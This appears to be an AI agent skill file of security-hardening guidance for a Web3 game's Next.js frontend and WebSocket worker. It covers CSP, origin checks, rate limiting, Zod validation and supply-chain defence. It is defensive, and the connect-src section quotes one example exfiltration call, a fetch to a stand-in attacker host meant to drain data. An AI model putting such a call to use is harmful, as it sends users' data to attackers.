---
name: security-hardening-app
description: >-
  Application-level security hardening for CryptoDuels. CSP headers
  for Next.js 16 (proxy.ts nonce-based, strict-dynamic), CORS and WebSocket
  origin validation (CSWSH prevention), per-player rate limiting (Redis
  sliding window), HTTP security headers, input sanitization with Zod 4,
  env var validation at startup, XSS/CSRF prevention, supply chain defense,
  OWASP Top 10:2025 alignment, and security checklist for worker + frontend.
  Triggers on CSP, CORS, security headers, rate limit, origin,
  sanitize, XSS, CSRF, Helmet, input validation, env validation.
trigger: "cuando se endurecen la seguridad de la aplicación web y el worker"
scope: shared
auto_invoke:
  - "Configuring security headers for Next.js"
  - "Setting up WebSocket origin validation"
  - "Implementing per-player rate limiting"
  - "Validating environment variables at startup"
allowed-tools: Read Edit Write Glob Grep Bash
metadata:
  filePattern:
    - "**/proxy.ts"
    - "**/middleware*"
    - "**/*security*"
    - "**/*cors*"
    - "**/*rate-limit*"
    - "**/next.config*"
  priority: 75
  updated: "2026-04-01"
  versions:
    nextjs: "16.2"
    zod: "4.x"
    owasp: "2025"
---

## Context Economy

> **Lazy-load rule**: Do NOT read sub-files in this skill directory upfront. Only load them when the specific topic is needed:
> - `references/security-examples.md` — load only when needing concrete CSP, CORS, or rate limiting code examples
>
> Reading all sub-files eagerly wastes context tokens and degrades response quality.

# Application Security Hardening

## Security Layers

```
Internet
  └─ CDN / Vercel Edge ────────── DDoS, bot filtering, geo-blocking
       └─ Next.js proxy.ts ───── CSP nonce, security headers, auth redirect
            └─ Next.js App ───── React auto-escape, no dangerouslySetInnerHTML
                 └─ Worker WS ── Origin validation, SIWE auth, rate limiting
                      └─ App logic ── Zod schema, Zod .transform() sanitize
                           └─ Blockchain ── On-chain invariants, VRF, USDC
```

Each layer defends independently. Never rely on a single layer.

## CryptoDuels Attack Surface

| Vector | Where | Mitigation |
|--------|-------|-----------|
| XSS via injected script | Frontend | CSP + nonce; React auto-escape |
| WS hijacking (cross-origin) | Worker WS | `Origin` header validation on upgrade |
| CSRF (cookie auth) | Worker HTTP | Not applicable — CryptoDuels uses JWT in first WS message |
| DDoS / message flood | Worker | Redis sliding-window rate limit per player |
| Replay attack (signed msgs) | Worker | SIWE nonce consumed on first use (see `siwe-authentication`) |
| Env var leakage | Both | Zod env schema + never log values; `NEXT_PUBLIC_` prefix only for safe vars |
| Injection via display name | Frontend | Sanitize RNS names before render; no `dangerouslySetInnerHTML` |
| Clickjacking | Frontend | `X-Frame-Options: DENY` + CSP `frame-ancestors 'none'` |
| MIME sniffing | Both | `X-Content-Type-Options: nosniff` |
| Info leakage via headers | Both | Remove `X-Powered-By`, `Server` headers |
| Supply chain (OWASP A03) | Both | `pnpm audit` in CI; lock file committed; Socket.dev |
| Exceptional conditions (OWASP A10) | Both | Zod `.safeParse` + structured error handling; never crash on bad input |

## CSP Headers (Next.js 16 `proxy.ts`)

Next.js 16 renames `middleware.ts` → `proxy.ts`. Nonce-based CSP requires
dynamic rendering (proxy generates a fresh nonce per request). Next.js
automatically extracts the nonce from the CSP header and applies it to
framework-generated `<script>` and `<style>` tags during SSR.

**CryptoDuels-specific directives:**
- `connect-src`: must allow `wss://ws.cryptoduels.gg` (worker) + Ronin RPC + WalletConnect relay
- `script-src`: nonce + `strict-dynamic`; no `unsafe-inline`; `'unsafe-eval'` in dev only
- `style-src`: nonce in production; `'unsafe-inline'` in dev (HMR injects styles without nonce)
- `frame-ancestors 'none'`: no embedding
- `upgrade-insecure-requests` in production only

**Known caveats (Next.js 16.2):**
- `cacheComponents` is **incompatible** with nonce-based CSP (inline `<head>` scripts lose nonce)
- PPR (Partial Prerendering) is incompatible with nonces (static shell has no nonce)
- SRI is Webpack-only, not supported with Turbopack (default in Next.js 16)
- All pages using nonces must be dynamically rendered (no ISR/SSG)

Key pattern — generate nonce in `proxy.ts`, pass via `x-nonce` request header
so Server Components can read it via `(await headers()).get('x-nonce')`:

```ts
// src/proxy.ts
import { NextRequest, NextResponse } from 'next/server';
import { buildCsp } from '@/security/csp-config';

export function proxy(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');
  const csp = buildCsp(nonce);

  const reqHeaders = new Headers(request.headers);
  reqHeaders.set('x-nonce', nonce);
  reqHeaders.set('Content-Security-Policy', csp);

  const res = NextResponse.next({ request: { headers: reqHeaders } });
  res.headers.set('Content-Security-Policy', csp);
  addSecurityHeaders(res.headers);
  return res;
}
```

**CSP rollout strategy**: Deploy `Content-Security-Policy-Report-Only` first
to detect violations in production traffic without blocking. Once clean, switch
to enforcing `Content-Security-Policy`.

See `references/security-examples.md` → `csp-config.ts` for the full policy builder.

## HTTP Security Headers

Set in `proxy.ts` (dynamic routes) and `next.config.mjs` `headers()` (static assets).

| Header | Value | Why |
|--------|-------|-----|
| `Strict-Transport-Security` | `max-age=31536000; includeSubDomains; preload` | Force HTTPS |
| `X-Content-Type-Options` | `nosniff` | Block MIME sniffing |
| `X-Frame-Options` | `DENY` | Clickjacking fallback (CSP is primary) |
| `X-XSS-Protection` | `0` | Disabled — deprecated, rely on CSP instead |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | Limit referrer leakage |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=(), payment=(), usb=(), serial=(), unload=()` | Disable unneeded APIs; `unload=()` enables bfcache |
| `Cross-Origin-Opener-Policy` | `same-origin` | Process isolation |
| `Cross-Origin-Resource-Policy` | `same-origin` | Block cross-origin resource loads |

For the Worker (Express/raw `http`): use `helmet()` with custom CSP disabled
(worker has no HTML). Keep HSTS, nosniff, no-referrer, frameguard.

## CORS Configuration

WebSocket does **not** use CORS — the browser does not enforce CORS on WS
upgrade requests. The sole defense is server-side `Origin` validation.

For any HTTP endpoints on the worker (health check, REST):
- Whitelist `https://cryptoduels.gg` only in production
- In dev: also allow `http://localhost:3000`
- Never use `origin: '*'` in production

```ts
const ALLOWED_ORIGINS = new Set(
  process.env.NODE_ENV === 'production'
    ? ['https://cryptoduels.gg']
    : ['https://cryptoduels.gg', 'http://localhost:3000']
);
```

## WebSocket Origin Validation (CSWSH Prevention)

WebSocket handshake is HTTP; the browser sends the `Origin` header automatically.
The server **must** reject upgrades from unlisted origins — browsers cannot forge
this header, but non-browser tools can. Origin validation blocks **Cross-Site
WebSocket Hijacking (CSWSH)** — an attack where a malicious page opens a WS
connection using the victim's browser cookies/context.

```ts
// apps/worker/src/ws/origin-validator.ts
import type { IncomingMessage } from 'http';

const ALLOWED_WS_ORIGINS = new Set(
  process.env.NODE_ENV === 'production'
    ? ['https://cryptoduels.gg']
    : ['https://cryptoduels.gg', 'http://localhost:3000']
);

export function isOriginAllowed(req: IncomingMessage): boolean {
  const origin = req.headers.origin;
  if (!origin) return false; // reject missing origin in production
  return ALLOWED_WS_ORIGINS.has(origin);
}
```

Wire into `ws` server via `verifyClient`:

```ts
const wss = new WebSocketServer({
  server,
  maxPayload: 64 * 1024, // 64 KB cap
  perMessageDeflate: false, // disable compression — prevents CRIME-style attacks
  verifyClient: ({ req }, cb) => cb(isOriginAllowed(req), 403, 'Forbidden'),
});
```

**Always use `wss://` (TLS 1.2+)** in production — never unencrypted `ws://`.

See `references/security-examples.md` → `ws-origin-validator.ts` for full code.

## Per-Player Rate Limiting (Worker)

Use Redis sorted sets (sliding window) — immune to window-boundary burst attacks
that affect fixed-window counters.

Algorithm: store timestamps as sorted set scores; prune old entries; check count;
add new entry — all in one atomic Lua script (`EVAL`).

Key namespace: `rl:{playerId}:{messageType}`

| Message type | Limit | Window |
|-------------|-------|--------|
| `join_queue` | 3 | 60 s |
| `cancel_queue` | 5 | 60 s |
| Any WS message | 120 | 60 s |
| `ping` | 2 | 30 s |

On limit exceeded: send `{ type: 'error', code: 'RATE_LIMITED' }` then close the connection after 3 violations.

See `references/security-examples.md` → `rate-limiter.ts` for full Lua + Redis implementation.

**Fail-open**: if Redis is unavailable, log the error and allow the message
(availability > brief loss of rate limiting).

**TTL best practice**: Set Redis key TTL to `windowSeconds * 2`. The previous
window's data must survive into the next window for weighted sliding window
calculations. A TTL of twice the window guarantees this.

## Input Sanitization (Zod 4)

All WS messages validated with Zod 4 at the message router boundary — cross-ref
`data-validation-patterns` skill and `zod-4` skill for full patterns.

For XSS protection on string fields, consider `zod-xss-sanitizer` which extends
Zod with HTML sanitization (works with `sanitize-html` under the hood).

Additional rules for CryptoDuels:

| Data | Risk | Mitigation |
|------|------|-----------|
| Player display name (RNS) | HTML injection in lobby UI | `.transform(s => s.replace(/<[^>]*>/g, ''))` |
| Game type param | Enum injection | `z.enum(['coin_flip', 'dice', 'higher_lower'])` |
| Entry amount | Overflow / negative | `z.bigint().positive().max(MAX_ENTRY)` |
| WS message type | Unknown handler dispatch | `z.enum([...validTypes])` — reject unknown |

Use Zod `.strip()` (default) to drop unknown keys. Never use `.passthrough()` on untrusted input.

```ts
// Parse at WS message handler entry point
const result = messageSchema.safeParse(rawData);
if (!result.success) {
  ws.send(JSON.stringify({ type: 'error', code: 'INVALID_MESSAGE' }));
  return;
}
const msg = result.data; // typed, validated, unknown keys stripped
```

## Env Var Validation

Validate at process startup — fail fast before the server accepts any connection.
Never log env var values (only key names in error output).

```ts
// apps/worker/src/config/env.ts
import { z } from 'zod';

const schema = z.object({
  NODE_ENV: z.enum(['development', 'test', 'production']).default('development'),
  PORT: z.coerce.number().int().min(1).max(65535).default(3001),
  RONIN_RPC_URL: z.string().url(),
  RONIN_WS_URL: z.string().url(),
  OPERATOR_PRIVATE_KEY: z.string().regex(/^0x[0-9a-fA-F]{64}$/),
  VAULT_ADDRESS: z.string().regex(/^0x[0-9a-fA-F]{40}$/),
  USDC_ADDRESS: z.string().regex(/^0x[0-9a-fA-F]{40}$/),
  VRF_ADDRESS: z.string().regex(/^0x[0-9a-fA-F]{40}$/),
  SENTRY_DSN: z.string().url().optional(),
});

const parsed = schema.safeParse(process.env);
if (!parsed.success) {
  const missing = parsed.error.errors.map(e => e.path.join('.')).join(', ');
  console.error(`[startup] Missing/invalid env vars: ${missing}`);
  process.exit(1);
}

export const env = parsed.data;
```

See `references/security-examples.md` → `env-validator.ts` for the frontend
(`apps/web`) version with `NEXT_PUBLIC_` vars.

## XSS Prevention (Frontend)

React auto-escapes all rendered strings. Dangerous patterns to avoid:

| Pattern | Risk | Safe alternative |
|---------|------|-----------------|
| `dangerouslySetInnerHTML` | Direct XSS | Never use with user data |
| `href="javascript:..."` | JS execution | Validate URLs: only `https://` or `/` |
| Unvalidated URL params in `href` | Open redirect + XSS | `z.string().url().startsWith('https://')` |
| `eval()`, `new Function()` | Code execution | Never |
| Unescaped RNS names in `title` attr | Attribute injection | Render as text nodes only |

The nonce-based CSP blocks any injected `<script>` tags even if one of the above
is accidentally introduced.

## CSRF for WebSocket

Traditional CSRF does not apply to CryptoDuels WebSocket because:
1. CryptoDuels uses JWT passed in the first WS message body — not cookies
2. Browsers cannot attach custom WS message bodies cross-origin
3. `Origin` header validation (see above) blocks cross-origin upgrade attempts

If cookie-based auth is ever added: validate `Origin` AND use a CSRF token in
the first handshake message.

## Security Checklist

| # | Check | Layer |
|---|-------|-------|
| 1 | `proxy.ts` generates nonce per request, CSP set on response | Frontend |
| 2 | All security headers in table above present on HTML responses | Frontend |
| 3 | `next.config.mjs` `headers()` covers static routes | Frontend |
| 4 | No `dangerouslySetInnerHTML` with user-controlled data | Frontend |
| 5 | All URL params validated before use in `href` | Frontend |
| 6 | WS server `verifyClient` rejects unlisted origins | Worker |
| 7 | `maxPayload: 64 * 1024` set on WS server | Worker |
| 8 | Redis sliding-window rate limit on all message types | Worker |
| 9 | All incoming WS messages parsed through Zod schema | Worker |
| 10 | `.strip()` (not `.passthrough()`) on untrusted message schemas | Worker |
| 11 | Env vars validated at startup with `process.exit(1)` on failure | Worker |
| 12 | `OPERATOR_PRIVATE_KEY` never logged, never in error messages | Worker |
| 13 | `helmet()` applied to any HTTP endpoints on the worker | Worker |
| 14 | `npm audit` gate in CI pipeline | Both |
| 15 | SIWE nonce consumed on first use (no replay) | Worker |

## Anti-Patterns

| Anti-Pattern | Why Dangerous |
|-------------|--------------|
| `origin: '*'` on WS or HTTP | Allows any domain to connect |
| Skip `verifyClient` in production | WS hijacking via malicious page |
| Fixed-window rate limiting | Boundary burst doubles effective limit |
| `process.env.SECRET` used without validation | Silent `undefined` causes runtime crash or bypass |
| Logging `OPERATOR_PRIVATE_KEY` on error | Key leakage in log aggregators |
| `dangerouslySetInnerHTML` with RNS names | XSS through user-controlled blockchain data |
| `unsafe-inline` in CSP `script-src` | Nullifies XSS protection entirely |
| Using `middleware.ts` in Next.js 16 | Deprecated — use `proxy.ts` |
| No `maxPayload` on WS server | Message flood exhausts memory |
| `perMessageDeflate: true` on WS | CRIME-style compression side-channel attack |
| `.passthrough()` on user input schemas | Unknown fields bypass validation |
| Hardcoding RPC URL with API key in code | Key in git history |
| `X-XSS-Protection: 1` | Deprecated, creates new attack vectors — set to `0` |
| `cacheComponents` + nonce CSP | Inline `<head>` scripts lose nonce — incompatible |
| `'unsafe-eval'` in production CSP | Opens script injection; use `'wasm-unsafe-eval'` for WebAssembly only |
| Unencrypted `ws://` in production | Eavesdropping and MITM — always `wss://` with TLS 1.2+ |

## Mock Data Isolation

Mock files (fake balances, fixture duel results, test VRF seeds) **must never execute in production**. Every mock file must call `assertMockMode()` at **module scope** (not inside a function):

```ts
// packages/shared/src/testing/assert-mock-mode.ts
export const assertMockMode = (): void => {
  if (process.env.NODE_ENV === 'production') {
    throw new Error('Mock data loaded in production — critical security violation');
  }
};
```

**Where**: `__mocks__/*.ts`, `**/fixtures/*.ts`, `**/test-data/*.ts`, any file exporting `MOCK_`/`FAKE_`/`STUB_` values.

**CI check**: grep mock files for `assertMockMode()` — fail build if missing.

**Anti-pattern**: `process.env.NODE_ENV !== 'production' ? await import('./mocks') : null` — dynamic imports are NOT reliably tree-shaken. The module-scope guard is the only reliable defense.

## Static Config Freezing

Game registries, tier configs, fee tables, contract addresses — use `Object.freeze()` + `as const` at point of definition. Without freezing, a player can mutate exported objects via browser console (`FEE_TABLE.tier1.bps = 0`).

For nested objects, use a recursive `deepFreeze()` utility (`Object.freeze()` is shallow).

| Config to freeze | Location |
|-----------------|----------|
| Game registry | `packages/shared/src/config/game-registry.ts` |
| Tier config | `packages/shared/src/config/tier-config.ts` |
| Fee tables | `packages/shared/src/config/fee-tables.ts` |
| Contract addresses | `packages/shared/src/config/addresses.ts` |
| WS message type enums | `packages/shared/src/ws/message-types.ts` |

## Supply Chain Defense

A compromised dependency can drain every connected wallet. The Ledger Connect Kit hack (Dec 2023, ~$600K stolen) started with a compromised npm account that published a version containing a wallet drainer. CryptoDuels handles real money — supply chain is a critical attack surface.

### Pin Critical Web3 Dependencies

**Exact versions (no `^`) for any package that touches private keys, signatures, or wallet connections:**

```jsonc
// package.json — these MUST be pinned
{
  "viem": "2.31.1",           // NOT "^2.31.1"
  "wagmi": "2.15.4",          // NOT "^2.15.4"
  "@sky-mavis/tanto-widget": "0.5.0"  // NOT "^0.5.0"
}
```

**Why**: A `^` range auto-installs patch/minor updates. If the package's npm account is compromised, `pnpm install` on the next deploy silently pulls the malicious version. Pinning forces explicit, reviewable upgrades.

**Other deps** (React, Tailwind, Zod, etc.) can use `^` — they don't handle keys/signatures and are harder to weaponize.

### CI Audit Gate

```bash
# Add to CI pipeline (when CI exists)
pnpm audit --audit-level=high
```

If any dependency has a HIGH or CRITICAL advisory, the pipeline fails. This catches known vulnerabilities before deploy — not zero-days, but covers the common case.

### Real-Time Monitoring

- **Socket.dev GitHub App**: installs in 2 minutes, comments on PRs when a dependency introduces a known supply chain risk (typosquatting, install scripts, obfuscated code, maintainer takeover). Free for open source, paid for private repos.
- Reviews new and updated deps automatically — catches what `pnpm audit` misses (audit only covers CVEs, not behavioral risks).

### Lockfile Policy

- `pnpm-lock.yaml` is **ALWAYS committed** — never in `.gitignore`
- The lockfile pins exact resolved versions for the entire dependency tree
- Without it, `pnpm install` resolves fresh versions → supply chain risk window
- CI should use `pnpm install --frozen-lockfile` to fail if lockfile is out of sync

### Suspicious Transitive Dependency Audit

When reviewing dependency changes (Dependabot PRs, manual upgrades):

```bash
# Check why a suspicious package is in the tree
pnpm why <package-name>

# Example: unexpected crypto package appeared
pnpm why crypto-browserify
```

Look for: packages with install scripts (`preinstall`, `postinstall`), packages with very few downloads, packages that changed maintainer recently, packages with obfuscated code.

---

## connect-src Whitelist

The CSP `connect-src` directive controls which URLs the browser can fetch/connect to. For a Web3 app that handles real money, this is the last line of defense against injected drainer scripts that try to exfiltrate data to attacker-controlled servers.

### Allowed Origins (Production)

```
connect-src 'self' wss://ws.cryptoduels.gg https://api-gateway.skymavis.com https://*.sentry.io
```

| Origin | Purpose |
|--------|---------|
| `'self'` | Same-origin API calls, static assets |
| `wss://ws.cryptoduels.gg` | Worker WebSocket (matchmaking, game state) |
| `https://api-gateway.skymavis.com` | Ronin RPC via Sky Mavis gateway |
| `https://*.sentry.io` | Error tracking |

**Everything else is blocked.** If an XSS payload or compromised dependency tries to `fetch('https://attacker.com/drain')`, the browser refuses the request.

### Implementation

In the CSP builder (`buildCsp` function in `proxy.ts`):

```ts
const connectSrc = [
  "'self'",
  process.env.NEXT_PUBLIC_WS_URL!,        // wss://ws.cryptoduels.gg
  'https://api-gateway.skymavis.com',      // Ronin RPC
  'https://*.sentry.io',                   // Error tracking
].join(' ');
```

### Development Override

In dev, also allow `ws://localhost:*` and `http://localhost:*` for local worker and HMR. Never allow `*` or `https:` (wildcard scheme) — defeats the purpose entirely.

### When Adding New Services

If a new third-party service needs browser connectivity (analytics, feature flags, etc.):
1. Add the exact origin to the CSP builder
2. Document why it's needed in this section
3. Prefer server-side proxying over direct browser→third-party connections

---

## DDoS Defense Stack

Gaming was the #1 targeted sector for DDoS in 2025 (94% YoY increase per Cloudflare). CryptoDuels needs layered defense:

| Layer | Defense | Config |
|-------|---------|--------|
| **Edge** | Cloudflare Spectrum for WS protection (free tier covers 1 domain). Alternative: Cloudflare Proxy in front of Railway | Spectrum on `wss://ws.cryptoduels.gg` |
| **Connection** | Max 3 WS connections per IP, idle timeout 60s, max message size 4KB | Enforced in upgrade handler (see `ws-protocol` skill) |
| **Application** | Per-player rate limit (Redis sliding window, already covered above) + per-IP rate limit (60 msg/min) | Per-IP uses same Redis sliding window, key: `rl:ip:{ip}:global` |
| **Infrastructure** | Railway auto-scaling, health checks trigger failover | `healthcheckPath: /health` in `railway.toml` |

Per-IP rate limiting is separate from per-player: an unauthenticated attacker can flood connections before SIWE auth completes. The IP limit catches this.

## Operational Security (OpSec)

| Rule | Detail |
|------|--------|
| Key sharing | NEVER share operator private key via Slack/Discord/email |
| Key storage | Railway sealed environment variables (encrypted at rest, not visible in logs) |
| Deployer key | Hardware wallet (Ledger) for mainnet. Testnet can use hot wallet |
| npm supply chain | Verify packages before install: `pnpm why <package>`, check maintainer, check Socket.dev alerts |
| Account 2FA | Enable 2FA on GitHub, npm, Railway, Vercel — all accounts with deploy access |
| Admin operations | Multisig for admin operations post-MVP (see `gnosis-safe-multisig` skill) |

**Lesson from Munchables hack (2024)**: insider threat is real. A developer with deploy access inserted a backdoor. Multisig ensures no single person can execute admin operations unilaterally.

## Reference Map

| Skill | When to use |
|-------|-------------|
| `defi-security` | Smart contract security, reentrancy, VRF edge cases |
| `vulnerability-scanner` | Automated scanning, OWASP checklist |
| `siwe-authentication` | SIWE nonce lifecycle, replay prevention |
| `data-validation-patterns` | Full Zod patterns, transform chains, error formatting |
| `zod-4` | Zod 4 breaking changes, new validation patterns |
| `nextjs-rate-limiting-protection` | Next.js-specific rate limiting at the edge/proxy layer |

Full code examples: `references/security-examples.md`
